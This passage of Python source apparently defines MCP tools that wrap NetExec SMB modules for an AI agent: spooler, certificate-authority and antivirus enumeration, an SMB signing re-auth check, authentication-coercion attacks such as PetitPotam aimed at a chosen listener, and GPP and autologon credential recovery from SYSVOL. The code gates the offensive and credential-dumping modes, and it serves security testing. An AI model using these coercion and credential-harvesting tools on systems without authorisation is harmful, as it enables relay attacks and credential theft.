        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check whether the print spooler service is enabled (`-M spooler`). Read-only.

        `port` overrides the RPC port (default 135).
        """
        return await _run_module(
            get_config, "spooler", targets, offensive=False, options={"PORT": port},
            username=username, password=password, ntlm_hash=ntlm_hash, domain=domain,
            local_auth=local_auth, kerberos=kerberos, use_kcache=use_kcache,
            cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_enum_ca(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Hunt for ADCS Certificate Authorities over RPC (`-M enum_ca`). Read-only enumeration."""
        return await _run_module(
            get_config, "enum_ca", targets, offensive=False, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_enum_av(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate installed endpoint-protection / AV solutions (`-M enum_av`). Read-only."""
        return await _run_module(
            get_config, "enum_av", targets, offensive=False, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_coerce_plus(
        targets: list[str],
        listener: str | None = None,
        method: str | None = None,
        always: bool = False,
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check for / trigger authentication-coercion vulns (`-M coerce_plus`).

        With no `listener` the coercion targets localhost (harmless) -- a vulnerability
        **check**, so it runs in recon mode. Supplying a real `listener` IP makes the
        target authenticate to you (relay/coercion attack) -- that is **offensive** and
        requires NXC_MODE=full. `method` selects the technique (Petitpotam, DFSCoerce,
        ShadowCoerce, Printerbug, MSEven, All; default All); `always` tries all methods.
        """
        offensive = listener is not None
        options = {"LISTENER": listener, "METHOD": method}
        if always:
            options["ALWAYS"] = "True"
        return await _run_module(
            get_config, "coerce_plus", targets, offensive=offensive, options=options,
            username=username, password=password, ntlm_hash=ntlm_hash, domain=domain,
            local_auth=local_auth, kerberos=kerberos, use_kcache=use_kcache,
            cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_reauth_swap(
        targets: list[str],
        probe_user: str,
        probe_pass: str | None = None,
        probe_nthash: str | None = None,
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check whether an SMB server allows a cross-user re-auth swap (`-M reauth_swap`).

        A posture check for enforced SMB signing: the server is probed to see whether a
        session opened as one account can re-authenticate as a *different* account on the
        same connection. Recent Windows refuses that swap (ACCESS_DENIED, same-user re-auth
        only); a server that still allows it leaves enforced signing bypassable. Read-only
        (recon): it only drives session setup, nothing is written or executed.

        Needs a SECOND account, distinct from the login account, via `probe_user` plus
        `probe_pass` or `probe_nthash` (the second account's privileges do not matter). The
        result is in a structured `reauth_swap` list: `{host, verdict, detail}` with verdict
        `vulnerable` / `not_vulnerable` / `inconclusive` / `skipped` (signing not enforced).
        """
        if not probe_user or not probe_user.strip():
            raise ValueError(
                "probe_user is required for smb_reauth_swap: a second account, distinct "
                "from the login account (only a cross-user swap is refused, so the same "
                "account tests nothing)."
            )
        if not (probe_pass or probe_nthash):
            raise ValueError("smb_reauth_swap needs probe_pass or probe_nthash for the second account.")
        options = {"PROBE_USER": probe_user, "PROBE_PASS": probe_pass, "PROBE_NTHASH": probe_nthash}
        result = await _run_module(
            get_config, "reauth_swap", targets, offensive=False, options=options,
            username=username, password=password, ntlm_hash=ntlm_hash, domain=domain,
            local_auth=local_auth, kerberos=kerberos, use_kcache=use_kcache,
            cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["reauth_swap"] = parse_reauth_swap(result["stdout"])
        return result

    @mcp.tool()
    async def smb_gpp_password(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Recover GPP cPassword cleartext creds from SYSVOL (`-M gpp_password`).

        CREDENTIAL-DUMPING (NXC_MODE=loot or full): read-only, but harvests credential material.
        """
        return await _run_module(
            get_config, "gpp_password", targets, offensive=True, dump=True, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_gpp_autologin(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Recover autologon credentials from SYSVOL registry.xml (`-M gpp_autologin`).

        CREDENTIAL-DUMPING (NXC_MODE=loot or full): read-only, but harvests credential material.
        """
        return await _run_module(
            get_config, "gpp_autologin", targets, offensive=True, dump=True, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
